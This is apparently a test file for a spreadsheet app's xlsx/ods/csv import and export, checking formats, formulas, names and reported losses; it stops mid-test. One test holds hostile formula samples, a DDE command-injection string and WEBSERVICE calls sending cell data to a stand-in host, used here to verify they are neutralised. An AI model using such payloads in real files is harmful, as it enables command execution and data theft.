/** What survives a trip through a file, and what the list of losses says about the rest. */
import { describe, expect, test } from 'bun:test';
import { readFileSync } from 'node:fs';
import * as XLSX from 'xlsx';
import * as Y from 'yjs';
import { calculate } from './calculate';
import { addChart } from './charts';
import { codeOf, lookOfCode } from './excelCodes';
import { HARMLESS, leavesAs, nameStandsFor, writtenOut, type Names } from './excelFormulas';
import { exportBook, importBook, type ImportedWorkbook } from './fileAdapter';
import { fileBook, writeBook } from './fileSnapshot';
import { cellKey, parseFormula } from './formula';
import { joinCells, joinedCells } from './merges';
import { addCfRule, addSheet, axes, cachedResultIsStale, cfRules, columnWidth, insertAxis, newSheet, noteMove, orderedSheets, removeSheet, renameSheet, setCell, setColumnWidth, setStyle, snapshot, styleOf, type CellStyle } from './model';

import { filledTo, fromOpenFormula, openFormula, plainReferences } from './fileReferences';
import { Marks, openParts, openStyle } from './openFile';

const HOUSEHOLD = new URL('../../../../scripts/fixtures/household.xlsx', import.meta.url);
const by = 'test';
type Zip = { FullPaths: string[]; FileIndex: { content: Uint8Array; size: number }[] };
/** Changes parts of a file by hand: what another program would have written there. */
function changed(file: ArrayBuffer, parts: Record<string, string | ((xml: string) => string)>): ArrayBuffer {
	const zip = XLSX.CFB.read(new Uint8Array(file), { type: 'array' }) as unknown as Zip, root = zip.FullPaths[0];
	for (const [path, part] of Object.entries(parts)) {
		const at = zip.FullPaths.indexOf(root + path);
		const xml = typeof part === 'string' ? part : part(new TextDecoder().decode(Uint8Array.from(zip.FileIndex[at].content)));
		if (at < 0) XLSX.CFB.utils.cfb_add(zip as never, `/${path}`, new TextEncoder().encode(xml));
		else Object.assign(zip.FileIndex[at], { content: new TextEncoder().encode(xml), size: new TextEncoder().encode(xml).length });
	}
	return Uint8Array.from(XLSX.CFB.write(zip as never, { fileType: 'zip', type: 'array', compression: true } as never) as unknown as number[]).buffer as ArrayBuffer;
}
const partOf = (file: ArrayBuffer, path: string) => {
	const zip = XLSX.CFB.read(new Uint8Array(file), { type: 'array' }) as unknown as Zip;
	return new TextDecoder().decode(Uint8Array.from(zip.FileIndex[zip.FullPaths.indexOf(zip.FullPaths[0] + path)].content));
};
function opened(book: ImportedWorkbook) {
	const doc = new Y.Doc(), data = doc.getMap<unknown>('data');
	doc.transact(() => writeBook(data, book));
	return at(data);
}
function at(data: Y.Map<unknown>, index = 0) {
	const { id, value: sheet } = orderedSheets(data)[index], rows = axes(sheet, 'rows').map((row) => row.id), columns = axes(sheet, 'columns').map((column) => column.id);
	const place = (name: string) => { const [, c, r] = /^([A-Z])(\d+)$/.exec(name)!; return { row: rows[Number(r) - 1], column: columns[c.charCodeAt(0) - 65] }; };
	return {
		data, id, sheet, rows, columns, place,
		type: (name: string, input: string) => setCell(data, id, place(name).row, place(name).column, input, by),
		look: (name: string, style: CellStyle) => setStyle(data, id, [place(name)], style, by),
		styleOf: (name: string) => styleOf(sheet, place(name).row, place(name).column),
		get shown() {
			const { values, errors, kept } = calculate(snapshot(data)), key = (name: string) => `${id}/${cellKey(place(name).row, place(name).column)}`;
			return { value: (name: string) => errors[key(name)] ?? values[key(name)] ?? null, kept: (name: string) => kept?.[key(name)] };
		},
		merges: () => { const book = snapshot(data).sheets[index]; return joinedCells(sheet, book.rows, book.columns, book.cells).map(({ r0, c0, r1, c1 }) => [r0, c0, r1, c1]); },
		corners: (from: string, to: string) => ({ r0: place(from).row, c0: place(from).column, r1: place(to).row, c1: place(to).column })
	};
}
function fresh() {
	const doc = new Y.Doc(), data = doc.getMap<unknown>('data');
	data.set('schema', 1);
	data.set('sheets', new Y.Map());
	addSheet(data, 'Budget', 20, 6);
	return at(data);
}
/** A plain file from the xlsx package, as other programs write them. */
const made = (cells: Record<string, XLSX.CellObject>, more: Record<string, unknown> = {}, ref = 'A1:F20') => XLSX.write({ SheetNames: ['Data'], Sheets: { Data: { '!ref': ref, ...cells, ...more } } } as XLSX.WorkBook, { type: 'array', bookType: 'xlsx' }) as ArrayBuffer;
const save = (sheet: ReturnType<typeof at>, format = 'xlsx', original?: ArrayBuffer) => exportBook(fileBook(sheet.data), format, sheet.id, original);

describe('number codes', () => {
	const cases: [string, CellStyle][] = [
		['General', {}], ['#,##0.00', { format: 'number', precision: 2 }], ['0', { format: 'number', precision: 0 }], ['0.0%', { format: 'percent', precision: 1 }],
		['yyyy-mm-dd', { format: 'date' }], ['[$-409]d\\-mmm\\-yy;@', { format: 'date' }], ['dd/mm/yyyy hh:mm', { format: 'datetime' }], ['h:mm AM/PM', { format: 'time' }], ['[h]:mm:ss', { format: 'time' }], ['mm:ss', { format: 'time' }],
		['"฿"#,##0.00', { format: 'currency', precision: 2, currency: 'THB' }], ['[$€-407]\\ #,##0.00', { format: 'currency', precision: 2, currency: 'EUR' }], ['$#,##0_);($#,##0)', { format: 'currency', precision: 0, currency: 'USD' }],
		['[$CHF]\\ #,##0.00', { format: 'currency', precision: 2, currency: 'CHF' }], ['[$¥-804]#,##0', { format: 'currency', precision: 0, currency: 'CNY' }], ['@', { format: 'text' }],
		// These say something Wabi can't show, so the number stays plain and the code stays with it.
		['00000', {}], ['# ?/?', {}], ['0.0,,"M"', {}], ['0.00E+00', {}]
	];
	for (const [code, look] of cases) test(code, () => {
		const { code: kept, ...found } = lookOfCode(code);
		expect(found).toEqual(look);
		if (kept) expect(codeOf({ ...found, code: kept })).toBe(code);
	});
	test('a code doesn’t outlive another choice of format', () => {
		expect(codeOf({ format: 'percent', precision: 1, code: '#,##0.00' })).toBe('0.0%');
		expect(codeOf({ format: 'currency', precision: 2, currency: 'EUR', code: '"฿"#,##0.00' })).toBe('[$€-2]\\ #,##0.00');
		expect(codeOf({ format: 'general', code: '00000' })).toBe('General');
	});
	test('every format of Wabi reads back as itself', () => {
		for (const currency of ['USD', 'EUR', 'GBP', 'THB', 'JPY', 'CNY', 'KRW', 'VND', 'MXN', 'CHF', 'BRL']) expect(lookOfCode(codeOf({ format: 'currency', currency, precision: 2 }))).toMatchObject({ format: 'currency', currency, precision: 2 });
		for (const format of ['date', 'time', 'datetime'] as const) expect(lookOfCode(codeOf({ format }, 0.5))).toMatchObject({ format });
	});
});

describe('names and tables are written out as cells', () => {
	const names: Names = {
		all: new Map([['RATE', "'Data'!$B$1"], ['TAX', '(7%)']]), local: new Map([['Other', new Map([['RATE', "'Other'!$C$1"]])]]),
		tables: new Map([['COSTS', { sheet: 'Data', top: 0, left: 0, bottom: 4, columns: ['Item', 'Amount'], heads: 1, totals: 1 }]])
	};
	for (const [text, sheet, out] of [
		['A1*Rate', 'Data', "A1*'Data'!$B$1"], ['A1*Rate', 'Other', "A1*'Other'!$C$1"], ['A1*Tax', 'Data', 'A1*(7%)'], ['"Rate"&A1', 'Data', '"Rate"&A1'],
		['SUM(Costs[Amount])', 'Other', "SUM('Data'!$B$2:$B$4)"], ['Costs[[#This Row],[Amount]]*2', 'Data', "'Data'!$B$3*2"], ['ROWS(Costs)', 'Data', "ROWS('Data'!$A$2:$B$4)"], ['Costs[[#Totals],[Amount]]', 'Data', "'Data'!$B$5"],
		['_xlfn._xlws.FILTER(A1:A3,B1:B3)', 'Data', 'FILTER(A1:A3,B1:B3)'], ['My.Rate+1E5', 'Data', 'My.Rate+1E5'], ['Data!A1', 'Other', "'Data'!A1"]
	] as const) test(`${text} on ${sheet}`, () => expect(writtenOut(text, sheet, 2, names)).toBe(out));
	test('only cells and plain values stand for a name', () => {
		expect(nameStandsFor("'My sheet'!$A$1:$B$2")).toBe("'My sheet'!$A$1:$B$2");
		for (const text of ["'[other.xlsx]Sheet1'!$A$1", 'WEBSERVICE("x")', 'OFFSET(Data!$A$1,1,0)', '#REF!']) expect(nameStandsFor(text)).toBeNull();
	});
});

describe('a file and back', () => {
	test('days, money, percent, looks, widths, merged cells and color rules survive', async () => {
		const book = fresh();
		for (const [name, input] of Object.entries({ A1: 'House', A3: 'Rent', B3: '640.5', A4: 'Paid on', B4: '46386', A5: 'Share', B5: '0.125', A6: 'Starts', B6: '0.5', B7: '=B3*B5', B8: '=IF(B3>500,"high","low")' })) book.type(name, input);
		book.look('B3', { format: 'currency', currency: 'THB' });
		book.look('B4', { format: 'date' });
		book.look('B5', { format: 'percent', precision: 1 });
		book.look('B6', { format: 'time' });
		const dressed: CellStyle = { bold: true, italic: true, underline: true, color: '#9c0006', fill: '#ffeb9c', align: 'center', wrap: true, border: true };
		book.look('A1', dressed);
		setColumnWidth(book.data, book.id, book.columns[0], 240, by);
		joinCells(book.data, book.id, book.corners('A1', 'C1'), by);
		addCfRule(book.data, book.id, { ...book.corners('B3', 'B8'), op: 'gt', a: '100', fill: '#ffc7ce', bold: true }, by);
		addCfRule(book.data, book.id, { ...book.corners('A3', 'A8'), op: 'contains', a: 'Re"nt?', color: '#006100' }, by);
		const file = await save(book), again = opened(await importBook(file.bytes, 'budget.xlsx'));
		expect(file.left).toEqual([]);
		for (const name of ['A1', 'A3', 'B3', 'B4', 'B5', 'B6', 'B7', 'B8']) expect(again.shown.value(name)).toEqual(book.shown.value(name));
		expect(again.styleOf('A1')).toEqual(dressed);
		expect(again.styleOf('B3')).toMatchObject({ format: 'currency', currency: 'THB', precision: 2 });
		expect(again.styleOf('B4').format).toBe('date');
		expect(again.styleOf('B5')).toMatchObject({ format: 'percent', precision: 1 });
		expect(again.styleOf('B6').format).toBe('time');
		expect(Math.abs(columnWidth(again.sheet, again.columns[0]) - 240)).toBeLessThanOrEqual(8);
		expect(again.merges()).toEqual([[0, 0, 0, 2]]);
		expect(cfRules(again.sheet).map(({ op, a, fill, color, bold }) => ({ op, a, fill, color, bold }))).toEqual([{ op: 'gt', a: '100', fill: '#ffc7ce', color: undefined, bold: true }, { op: 'contains', a: 'Re"nt?', fill: undefined, color: '#006100', bold: undefined }]);
		// Once more: nothing wanders.
		const second = await save(again);
		expect(partOf(second.bytes, 'xl/worksheets/sheet1.xml')).toBe(partOf(file.bytes, 'xl/worksheets/sheet1.xml'));
	});
	test('amounts and days that show as text leave as numbers, and no column is too narrow for them', async () => {
		const book = fresh();
		for (const [name, input] of Object.entries({ A1: '1,200.50', A2: '2026-12-30', A3: '50%', A4: "'640", A5: '00123', B1: '1234567', B2: '=SUM(A1,B1)', C1: 'words' })) book.type(name, input);
		book.look('B1', { format: 'currency', currency: 'THB' });
		const { bytes } = await save(book), read = XLSX.read(bytes, { type: 'array', cellNF: true, cellStyles: true }).Sheets.Budget;
		expect([read.A1.v, read.A2.v, read.A3.v, read.A4.v, read.A5.v]).toEqual([1200.5, 46386, 0.5, '640', '00123']);
		expect([read.A1.w, read.A3.w]).toEqual(['1,200.50', '50%']);
		expect(read.B2.v).toBe(1235767.5);
		expect(read['!cols']![1].wpx!).toBeGreaterThan(120);
		expect(read['!cols']![2].wpx!).toBeLessThan(110);
	});
	test('the code of the file comes back exactly', async () => {
		const codes = ['00000', '0.0,,"M"', '# ?/?', 'ddd d/m', '_-* #,##0.00\\ [$kr-41D]_-'], cells = Object.fromEntries(codes.map((z, i) => [`A${i + 1}`, { t: 'n', v: 1234.5, z } as XLSX.CellObject]));
		const book = opened(await importBook(made(cells), 'codes.xlsx')), read = XLSX.read((await save(book)).bytes, { type: 'array', cellNF: true });
		expect(codes.map((_, i) => read.Sheets.Data[`A${i + 1}`].z)).toEqual(codes);
	});
	test('a function has the name each kind of file knows it by', () => {
		const book = fresh();
		for (const [typed, excel, open] of [['BAHTTEXT(5)', 'BAHTTEXT(5)', 'COM.MICROSOFT.BAHTTEXT(5)'], ['AGGREGATE(9,6,A1:A3)', '_xlfn.AGGREGATE(9,6,A1:A3)', 'COM.MICROSOFT.AGGREGATE(9,6,A1:A3)'], ['XOR(TRUE)', '_xlfn.XOR(TRUE)', 'XOR(TRUE)'], ['SUM(A1:A3)', 'SUM(A1:A3)', 'SUM(A1:A3)']]) {
			const version = { id: 'v', cell: 'c', input: `=${typed}`, parents: [], expression: parseFormula(`=${typed}`, snapshot(book.data), book.id, undefined, HARMLESS) };
			expect((['xlsx', 'ods'] as const).map((format) => (leavesAs(version, snapshot(book.data), book.id, format, false) as { formula: string }).formula)).toEqual([excel, open]);
		}
	});
	test('formulas with several values stay one formula', async () => {
		const book = fresh();
		['a', 'b', 'a', 'c'].forEach((word, i) => book.type(`A${i + 1}`, word));
		book.type('C1', '=UNIQUE(A1:A4)');
		book.type('D1', '=SUM(LEN(A1:A4)*2)');
		const { bytes } = await save(book), read = XLSX.read(bytes, { type: 'array', cellFormula: true, xlfn: true }).Sheets.Budget;
		expect(read.C1).toMatchObject({ f: '_xlfn.UNIQUE(A1:A4)', F: 'C1:C3', v: 'a' });
		expect([read.C2.v, read.C3.v]).toEqual(['b', 'c']);
		expect(read.D1.F).toBe('D1:D1');
		const again = opened(await importBook(bytes, 'list.xlsx'));
		again.type('A2', 'z');
		expect(['C1', 'C2', 'C3', 'D1'].map((name) => again.shown.value(name))).toEqual(['a', 'z', 'c', 8]);
	});
});

describe('formulas Wabi can’t work out', () => {
	const cells = { A1: { t: 'n', v: -100 }, A2: { t: 'n', v: 110 }, B1: { t: 'n', v: 46000 }, B2: { t: 'n', v: 46365 }, C1: { t: 'n', v: 0.1, f: 'XIRR(A1:A2,B1:B2)', z: '0.0%' }, C2: { t: 'n', v: 1.1, f: 'C1+1' }, C3: { t: 'n', v: 3, f: 'SUM({1,2})' } } as Record<string, XLSX.CellObject>;
	test('show their last result, and others go on counting with it', async () => {
		const file = await importBook(made(cells), 'loan.xlsx'), book = opened(file);
		expect(file.left).toEqual([{ what: 'results', count: 2, where: 'C1, C3' }]);
		expect([book.shown.value('C1'), book.shown.value('C2'), book.shown.value('C3')]).toEqual([0.1, 1.1, 3]);
		expect([book.shown.kept('C1'), book.shown.kept('C2'), book.shown.kept('A1')]).toEqual(['own', 'counts', undefined]);
		expect(cachedResultIsStale(book.data)).toBe(false);
		book.type('A2', '120');
		expect(cachedResultIsStale(book.data)).toBe(true);
		expect(book.shown.value('C1')).toBe(0.1);
	});
	test('go back as formulas, also after a row was added', async () => {
		const book = opened(await importBook(made(cells), 'loan.xlsx'));
		const before = await save(book, 'xlsx', made(cells)), read = (bytes: ArrayBuffer) => XLSX.read(bytes, { type: 'array', cellFormula: true }).Sheets.Data;
		expect(before.left).toEqual([]);
		expect([read(before.bytes).C1.f, read(before.bytes).C3.f]).toEqual(['XIRR(A1:A2,B1:B2)', 'SUM({1,2})']);
		insertAxis(book.data, book.id, 'rows', 0, by);
		const after = await save(book, 'xlsx', made(cells));
		expect(read(after.bytes).C2).toMatchObject({ f: 'XIRR(A2:A3,B2:B3)', v: 0.1 });
		// This one is only text to Wabi, and text doesn't move along.
		expect(read(after.bytes).C4).toMatchObject({ v: 3 });
		expect(read(after.bytes).C4.f).toBeUndefined();
		expect(after.left).toEqual([{ what: 'ranges', count: 1, where: 'C4' }]);
	});
	test('an error stays the error it was', async () => {
		const book = opened(await importBook(made({ A1: { t: 'e', v: 0x2a, w: '#N/A' }, A2: { t: 'e', v: 0x07, w: '#DIV/0!', f: 'XIRR(B1:B2,C1:C2)' } }), 'errors.xlsx'));
		expect([book.shown.value('A1'), book.shown.value('A2')]).toEqual(['#N/A', '#DIV/0!']);
	});
	test('one that reaches outside leaves as text and is named', async () => {
		const book = opened(await importBook(made({ A1: { t: 's', v: 'ok', f: 'WEBSERVICE("https://example.invalid/"&B1)' }, A2: { t: 'n', v: 1, f: 'SUM([1]Sheet1!A1)' }, A3: { t: 's', v: 'x', f: 'HYPERLINK("https://example.invalid/","x")' }, A4: { t: 'n', v: 2, f: 'cmd|\'/c calc\'!A0' } } as never), 'outside.xlsx'));
		const { bytes, left } = await save(book), sheet = XLSX.read(bytes, { type: 'array', cellFormula: true }).Sheets.Data;
		expect(Object.entries(sheet).filter(([name, cell]) => !name.startsWith('!') && (cell as XLSX.CellObject).f)).toEqual([]);
		expect(left.find((one) => one.what === 'texts')).toEqual({ what: 'texts', count: 2, where: 'A1, A3' });
		expect(partOf(bytes, 'xl/worksheets/sheet1.xml')).not.toContain('<f>');
	});
	test('neither a space before the bracket nor the sign of a text in the name of a sheet hides one', () => {
		const book = fresh(), wide = snapshot(book.data);
		wide.sheets[0].name = 'My "big" plan';
		const leaves = (input: string) => leavesAs({ id: 'v', cell: 'c', input, parents: [], cached: 1 }, wide, book.id, 'xlsx', false);
		for (const input of ['=RTD ("x",,"y")', '=DDE  ("a","b","c")', "='My \"big\" plan'!A1&WEBSERVICE(\"https://example.invalid/\"&A1)", "='My \"big\" plan'!A1&WEBSERVICE (A1)&\"\"", '=_xlfn.WEBSERVICE\n(A1)']) expect([input, leaves(input)]).toEqual([input, 'text']);
		expect(leaves("='My \"big\" plan'!A1+ACOS (1)")).toEqual({ formula: "'My \"big\" plan'!A1+ACOS (1)", ranges: false });
	});
});

describe('what the program the file comes from can do and Wabi can’t', () => {
	const n = (v: number, f?: string, F?: string) => ({ t: 'n', v, ...(f ? { f } : {}), ...(F ? { F } : {}) }) as XLSX.CellObject;
	const open = async (cells: Record<string, XLSX.CellObject>, parts: Parameters<typeof changed>[1] = {}) => { const file = changed(made(cells), parts), read = await importBook(file, 'x.xlsx'), book = opened(read); return { book, left: read.left, saved: () => save(book, 'xlsx', file), file }; };
	const formula = (bytes: ArrayBuffer, name: string) => XLSX.read(bytes, { type: 'array', cellFormula: true, xlfn: true }).Sheets.Data[name].f;
	test('a formula kept as text gets the names of the file back', async () => {
		const { saved } = await open({ A1: n(1), B1: n(4.5, 'SUM({1,2})*_xlfn.STDEV.S(A1:A3)'), B2: n(3, '_xlfn.LET(_xlpm.x,1,SUM({1,2})*_xlpm.x)') });
		const { bytes } = await saved();
		expect([formula(bytes, 'B1'), formula(bytes, 'B2')]).toEqual(['SUM({1,2})*_xlfn.STDEV.S(A1:A3)', '_xlfn.LET(_xlpm.x,1,SUM({1,2})*_xlpm.x)']);
	});
	test('one that fills several cells is named, and one in a single cell stays', async () => {
		const { book, left, saved } = await open({ A1: n(1), B1: n(2), A3: n(2, 'LINEST(A1:B1)', 'A3:B3'), B3: n(5), C3: n(9, 'IRR(IF(A1:B1<>0,A1:B1))', 'C3:C3') });
		expect(left).toEqual([{ what: 'results', count: 1, where: 'C3' }, { what: 'arrays', count: 1, where: 'A3:B3' }]);
		expect(['A3', 'B3', 'C3'].map((name) => book.shown.value(name))).toEqual([2, 5, 9]);
		const { bytes, left: lost } = await saved();
		expect(formula(bytes, 'C3')).toBe('IRR(IF(A1:B1<>0,A1:B1))');
		expect(lost).toEqual([{ what: 'arrays', count: 1, where: 'A3:B3' }]);
	});
	test('a name nobody can write out never turns into another number', async () => {
		const names = '<definedNames><definedName name="VAT">Data!$B$1*1</definedName><definedName name="Beside">Data!B1</definedName><definedName name="Fixed">Data!$B$1</definedName></definedNames>';
		const { book, saved } = await open({ A1: n(100), B1: n(7), C1: n(700, 'A1*VAT'), C2: n(6, 'Beside*2'), C3: n(14, 'Fixed*2') }, { 'xl/workbook.xml': (xml) => xml.replace('</sheets>', `</sheets>${names}`) });
		expect(['C1', 'C2', 'C3'].map((name) => book.shown.value(name))).toEqual([700, 6, 14]);
		const { bytes, left } = await saved();
		expect(['C1', 'C2', 'C3'].map((name) => formula(bytes, name))).toEqual([undefined, undefined, '$B$1*2']);
		expect(left.find(({ what }) => what === 'ranges')).toEqual({ what: 'ranges', count: 2, where: 'C1, C2' });
	});
	test('a sum over several sheets, and a function with more than Wabi knows, keep their result', async () => {
		const { book, saved } = await open({ A1: n(30, 'SUM(Data:Data!B2)'), A2: n(30, 'SUM(Q1:Data!B2)'), A3: n(4, 'INDEX(B1:C2,1,1,1)') });
		expect(['A1', 'A2', 'A3'].map((name) => book.shown.value(name))).toEqual([30, 30, 4]);
		const { bytes } = await saved();
		expect(formula(bytes, 'A1')).toBe('SUM(Data:Data!B2)');
	});
	test('nothing that can make a link out of text stays a formula', async () => {
		const { book, saved } = await open({ A1: n(1), B1: n(1, 'INDIRECT("A"&1)') });
		expect(book.shown.value('B1')).toBe(1);
		const { bytes, left } = await saved();
		expect(formula(bytes, 'B1')).toBeUndefined();
		expect(left).toEqual([{ what: 'texts', count: 1, where: 'B1' }]);
	});
	test('after cells moved, a formula kept as text leaves as its result', async () => {
		const { book, saved } = await open({ A1: n(1), B1: n(3, 'SUM({1,2}*A1)') });
		expect(formula((await saved()).bytes, 'B1')).toBe('SUM({1,2}*A1)');
		noteMove(book.data, book.id, by);
		const { bytes, left } = await saved();
		expect(formula(bytes, 'B1')).toBeUndefined();
		expect(left).toEqual([{ what: 'ranges', count: 1, where: 'B1' }]);
	});
	test('a formula kept as text that names a sheet leaves as its result once sheets have other names, and only that one', async () => {
		const cells = { A1: n(1), B1: n(3, 'SUM({1,2}*A1)'), C1: n(3, 'SUM({1,2}*Data!A1)') };
		const read = (bytes: ArrayBuffer) => { const { SheetNames, Sheets } = XLSX.read(bytes, { type: 'array', cellFormula: true }), first = Sheets[SheetNames[0]]; return { names: SheetNames, formulas: [first.B1.f, first.C1.f], value: first.C1.v }; };
		// A name no file takes, given while saving.
		const { book, saved } = await open(cells);
		expect(read((await saved()).bytes).formulas).toEqual(['SUM({1,2}*A1)', "SUM({1,2}*'Data'!A1)"]);
		addSheet(book.data, 'Q1/Q2', 3, 3);
		const { bytes, left } = await saved();
		expect(read(bytes)).toEqual({ names: ['Data', 'Q1 Q2'], formulas: ['SUM({1,2}*A1)', undefined], value: 3 });
		expect(left.map(({ what }) => what).sort()).toEqual(['ranges', 'sheetNames']);
		// Another sheet has the old name now.
		const { book: other, saved: again } = await open(cells);
		renameSheet(other.data, other.id, 'Old', by);
		addSheet(other.data, 'Data', 3, 3);
		expect(read((await again()).bytes)).toMatchObject({ names: ['Old', 'Data'], formulas: ['SUM({1,2}*A1)', undefined], value: 3 });
		// Nothing in the file names a sheet: the name may change.
		const { book: plain, saved: last } = await open({ A1: n(1), B1: cells.B1, C1: cells.B1 });
		renameSheet(plain.data, plain.id, 'Q1/Q2', by);
		expect(read((await last()).bytes)).toMatchObject({ names: ['Q1 Q2'], formulas: ['SUM({1,2}*A1)', 'SUM({1,2}*A1)'] });
	});
	test('the sheet it names is gone, whichever way, and another one has its name', async () => {
		const file = XLSX.write({ SheetNames: ['Data', 'Notes', 'More'], Sheets: { Data: { '!ref': 'A1:C1', A1: n(1), B1: n(3, 'SUM({1,2}*A1)'), C1: n(3, 'SUM({1,2}*Notes!A1)') }, Notes: { '!ref': 'A1:A1', A1: n(1) }, More: { '!ref': 'A1:A1', A1: n(1) } } } as XLSX.WorkBook, { type: 'array', bookType: 'xlsx' }) as ArrayBuffer;
		const after = async (steps: (data: Y.Map<unknown>, notes: string) => void) => {
			const book = opened(await importBook(file, 'x.xlsx'));
			steps(book.data, orderedSheets(book.data)[1].id);
			const { Data } = XLSX.read((await save(book, 'xlsx', file)).bytes, { type: 'array', cellFormula: true }).Sheets;
			return [Data.B1.f, Data.C1.f];
		};
		const kept = ['SUM({1,2}*A1)', "SUM({1,2}*'Notes'!A1)"], result = ['SUM({1,2}*A1)', undefined];
		expect(await after(() => {})).toEqual(kept);
		expect(await after((data) => { newSheet(data, 'Costs', by); renameSheet(data, orderedSheets(data)[2].id, 'Less', by); })).toEqual(kept);
		expect(await after((data, notes) => { removeSheet(data, notes, by); newSheet(data, 'notes', by); })).toEqual(result);
		expect(await after((data, notes) => { renameSheet(data, notes, 'Costs', by); removeSheet(data, notes, by); newSheet(data, 'Notes', by); })).toEqual(result);
		expect(await after((data, notes) => { renameSheet(data, notes, 'Costs', by); newSheet(data, 'Notes', by); removeSheet(data, notes, by); })).toEqual(result);
		expect(await after((data, notes) => { removeSheet(data, notes, by); renameSheet(data, orderedSheets(data)[1].id, 'Notes', by); })).toEqual(result);
	});
	test('a sum down to row 500 finds its rows', async () => {
		const { book, left } = await open({ A1: n(1), A2: n(2), B1: n(3, 'SUM(A1:A500)'), B2: n(2, 'COUNTIF($A$1:$AC$200,">0")') });
		expect(left).toEqual([]);
		book.type('A2', '5');
		expect(book.shown.value('B1')).toBe(6);
		expect([book.rows.length, book.columns.length]).toEqual([500, 29]);
	});
	test('joined cells with something under them, odd widths and thick borders are named', async () => {
		const file = made({ A1: n(1), B1: n(2) }, { '!merges': [{ s: { r: 0, c: 0 }, e: { r: 0, c: 2 } }], '!cols': [{ wpx: 20 }] }), { left } = await importBook(file, 'x.xlsx');
		expect(left).toEqual([{ what: 'apart', count: 1, where: 'A1' }, { what: 'widths' }]);
		const book = opened(await importBook(file, 'x.xlsx'));
		expect((await save(book, 'xlsx', file)).left).toContainEqual({ what: 'apart', count: 1, where: 'A1' });
	});
	test('somebody without the file is told that it may have had more', async () => {
		const { book } = await open({ A1: n(1), B1: n(2, 'A1*2') });
		expect((await save(book)).left).toEqual([{ what: 'elsewhere' }]);
		expect((await save(fresh())).left).toEqual([]);
	});
});

describe('nothing goes missing without a word', () => {
	test('a row beyond the last one is refused, also when the rows before it are empty', async () => {
		for (const row of [10001, 10002, 12000]) await expect(importBook(made({ A1: { t: 'n', v: 1 }, [`A${row}`]: { t: 'n', v: 100 } }, {}, `A1:A${row}`), 'x.xlsx')).rejects.toMatchObject({ key: 'office.sheets.file_grid' });
		expect((await importBook(made({ A1: { t: 'n', v: 1 }, A10000: { t: 'n', v: 100 } }, {}, 'A1:A10000'), 'x.xlsx')).sheets[0].rows).toBe(10000);
		// Only a height down there, and a list to choose from on another sheet: nothing is written beyond the room.
		const high = changed(made({ A1: { t: 'n', v: 1 } }), { 'xl/worksheets/sheet1.xml': (xml) => xml.replace('</sheetData>', '<row r="1048576" ht="12.8" customHeight="1"/></sheetData>').replace('</worksheet>', '<extLst><ext><x14:dataValidations count="1"><x14:dataValidation type="list"><x14:formula1><xm:f>Lists!$A$1:$A$3</xm:f></x14:formula1></x14:dataValidation></x14:dataValidations></ext></extLst></worksheet>') });
		expect((await importBook(high, 'x.xlsx')).sheets[0].cells).toHaveLength(1);
	});
	test('money in brackets counts in a CSV file, a code in brackets doesn’t', async () => {
		const read = opened(await importBook(new TextEncoder().encode('Paid\n"(1,200.50)"\n(500)\n(75)\n3000\n(081)').buffer as ArrayBuffer, 'x.csv'));
		read.type('B1', '=SUM(A2:A6)');
		read.type('B2', '=A3*2');
		expect([read.shown.value('B1'), read.shown.value('B2'), read.shown.value('A6')]).toEqual([1224.5, -1000, '(081)']);
	});
	test('notes and pictures as other programs write them', async () => {
		const file = changed(made({ A1: { t: 'n', v: 1 } }), {
			'xl/comments/comment1.xml': '<comments xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><commentList><comment ref="A1" authorId="0"><text><t>x</t></text></comment></commentList></comments>',
			'xl/drawings/drawing1.xml': '<wsDr xmlns="http://schemas.openxmlformats.org/drawingml/2006/spreadsheetDrawing"><oneCellAnchor><pic><nvPicPr/></pic></oneCellAnchor></wsDr>'
		});
		expect((await importBook(file, 'x.xlsx')).left).toEqual([{ what: 'pictures', count: 1 }, { what: 'notes', count: 1 }]);
	});
	test('a color rule for cells that are still empty stays, and one far outside is named', async () => {
		const rule = (area: string) => (xml: string) => xml.replace('</sheetData>', `</sheetData><conditionalFormatting sqref="${area}"><cfRule type="cellIs" dxfId="0" priority="1" operator="greaterThan"><formula>5</formula></cfRule></conditionalFormatting>`);
		const looks = (xml: string) => xml.replace(/<dxfs[^>]*\/>|<dxfs[\s\S]*<\/dxfs>/, '<dxfs count="1"><dxf><fill><patternFill><bgColor rgb="FFFFC7CE"/></patternFill></fill></dxf></dxfs>');
		const open = (area: string) => importBook(changed(made({ A1: { t: 'n', v: 1 } }), { 'xl/worksheets/sheet1.xml': rule(area), 'xl/styles.xml': looks }), 'x.xlsx');
		const near = await open('A200:A300'), book = opened(near);
		expect(near.left).toEqual([]);
		expect(book.rows.length).toBe(300);
		expect(cfRules(book.sheet)).toHaveLength(1);
		expect((await open('A5000:A5001')).left).toEqual([{ what: 'colors', count: 1 }]);
	});
	test('a text that looks like a code of the file format stays that text', async () => {
		for (const format of ['xlsx', 'ods']) {
			const book = fresh();
			for (const [name, input] of Object.entries({ A1: '_x0041_', A2: 'IMG_X1024_file_x0042_', A3: 'a\r\nb', A4: 'write &lt;b&gt; & &amp;amp;', B1: '=IF(A1="_x0041_",1,0)', B2: '=A4&" <x>"' })) book.type(name, input);
			const again = opened(await importBook((await save(book, format)).bytes, `x.${format}`));
			expect(['A1', 'A2', 'A4', 'B1', 'B2'].map((name) => again.shown.value(name))).toEqual(['_x0041_', 'IMG_X1024_file_x0042_', 'write &lt;b&gt; & &amp;amp;', 1, 'write &lt;b&gt; & &amp;amp; <x>']);
			expect(String(again.shown.value('A3')).replace('\r', '')).toBe('a\nb');
		}
	});
	test('a sheet named like such a code gets another name, and its formulas know it', async () => {
		for (const format of ['xlsx', 'ods']) {
			const book = fresh();
			addSheet(book.data, 'Photo_x1024_', 3, 3);
			at(book.data, 1).type('A1', '7');
			book.type('A1', "='Photo_x1024_'!A1*2");
			const { bytes, left } = await save(book, format), read = await importBook(bytes, `x.${format}`), again = opened(read);
			expect(read.sheets[1].name).toBe('Photo x1024_');
			expect(left.map(({ what }) => what)).toEqual(['sheetNames']);
			at(again.data, 1).type('A1', '8');
			expect(again.shown.value('A1')).toBe(16);
		}
	});
	test('codes of an OpenDocument text that share a sign, and those of a number format', () => {
		expect(new Marks().hideIn('<text:p>_x0041_x0042_ _x000d_x0041_</text:p><number:text>_x0041_</number:text>')).toBe('<text:p>_x005F_x0041_x005F_x0042_ _x000d_x0041_</text:p><number:text>_x0041_</number:text>');
	});
	test('a file that never ends a text is no reason to wait', () => {
		const since = performance.now();
		new Marks().hideIn('<text:p '.repeat(100000));
		expect(performance.now() - since).toBeLessThan(2000);
	});
	test('a formula made to be slow is read at once', () => {
		const since = performance.now();
